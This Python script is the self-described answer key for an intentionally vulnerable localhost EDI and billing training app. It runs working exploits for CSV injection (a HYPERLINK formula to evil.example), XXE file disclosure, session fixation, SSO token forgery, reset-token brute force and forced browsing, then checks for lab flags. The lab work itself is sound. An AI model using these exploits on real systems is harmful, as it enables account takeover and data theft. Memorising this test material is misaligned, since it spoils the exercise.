# SPOILER / ANSWER KEY: exploits every intended vulnerability and checks the result.
# Usage: python check_vulns.py [http://127.0.0.1:5001]   (Docker: http://127.0.0.1:8081)
import base64, email.utils, hashlib, http.cookiejar, sys, urllib.error, urllib.parse, urllib.request, uuid

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5001"


def client():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def raw(o, path, data=None, headers=None):
    if isinstance(data, dict):
        data = urllib.parse.urlencode(data).encode()
    r = urllib.request.Request(BASE + path, data, headers or {})
    try:
        resp = o.open(r, timeout=15)
    except urllib.error.HTTPError as e:
        resp = e
    return resp, resp.read().decode("utf-8", "replace")


def req(o, path, data=None, headers=None):
    return raw(o, path, data, headers)[1]


def login(user, pw, path="/login"):
    o = client()
    req(o, path, {"username": user, "password": pw})
    return o


def upload(o, name, content, ctype):
    b = uuid.uuid4().hex
    body = (f'--{b}\r\nContent-Disposition: form-data; name="file"; filename="{name}"\r\nContent-Type: {ctype}\r\n\r\n').encode() \
        + content + f"\r\n--{b}--\r\n".encode()
    return req(o, "/orders", body, {"Content-Type": f"multipart/form-data; boundary={b}"})


sato = login("sato-shoji", "sato123")
checks = {}

# 1. CSV Injection
upload(sato, "o.csv", '発注番号,品目,数量,金額,備考\nPO-900,テスト,1,100,"=HYPERLINK(""http://evil.example"",""click"")"\n'.encode("cp932"), "text/csv")
csv_out = sato.open(BASE + "/billing/export.csv").read().decode("cp932")
checks["CSV Injection"] = ("=HYPERLINK(", csv_out)

# 2. XXE (XML upload + legacy API with Shift_JIS)
xxe = '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE d [<!ENTITY x SYSTEM "secret/edi_master.conf">]><orders><order><po>PO-901</po><item>x</item><qty>1</qty><amount>1</amount><note>&x;</note></order></orders>'
checks["XXE (XML upload)"] = ("FLAG{xxe_edi_master_conf}", upload(sato, "o.xml", xxe.encode(), "text/xml"))
sjis = xxe.replace("UTF-8", "Shift_JIS").replace("<item>x", "<item>備品").encode("cp932")
checks["XXE (legacy API, Shift_JIS)"] = ("FLAG{xxe_edi_master_conf}", req(sato, "/api/legacy/import", sjis, {"Content-Type": "application/xml"}))

# 3. Session fixation: victim logs in with an attacker-chosen sid -> attacker reuses it
fixed = "fixed" + uuid.uuid4().hex[:8]
victim = client()
req(victim, f"/login?EDISESSID={fixed}", {"username": "suzuki", "password": "suzuki123"})
attacker = client()
checks["Session fixation"] = ("鈴木 部長", req(attacker, f"/profile?EDISESSID={fixed}"))

# 4. Predictable token: decode your own token and forge uid=1
tok = req(sato, "/profile").split("/sso?token=")[1].split("<")[0]
day = base64.b64decode(tok).decode().split(":")[1]
forged = base64.b64encode(f"1:{day}".encode()).decode()
forger = client()
req(forger, "/sso?token=" + forged)
checks["Predictable SSO token"] = ("FLAG{predictable_token_admin}", req(forger, "/admin"))

# 5. Reset token brute force: guess md5 within a few seconds of the Date header
v = client()
resp, _body = raw(v, "/reset", {"action": "request", "username": "admin"})
t0 = int(email.utils.parsedate_to_datetime(resp.headers["Date"]).timestamp())
for t in range(t0 - 5, t0 + 3):
    cand = hashlib.md5(f"admin{t}".encode()).hexdigest()[:10]
    if "変更しました" in req(v, "/reset", {"action": "confirm", "username": "admin", "token": cand, "password": "Pwned!2026"}):
        break
adm = login("admin", "Pwned!2026")
checks["Predictable reset token"] = ("FLAG{predictable_token_admin}", req(adm, "/admin"))

# 6. Forced browsing: a supplier opens the admin-only route and edits an amount
page = req(sato, "/admin/billing/edit")
req(sato, "/admin/billing/edit", {"id": 1, "amount": 1})
checks["Forced Browsing"] = ("FLAG{forced_browsing_billing}", page)
checks["Forced browsing (amount edit)"] = ("BL-001", req(sato, "/admin/billing/edit"))

fails = 0
for name, (needle, body) in checks.items():
    ok = needle in body
    fails += not ok
    print(("OK  " if ok else "FAIL"), name)
sys.exit(1 if fails else 0)
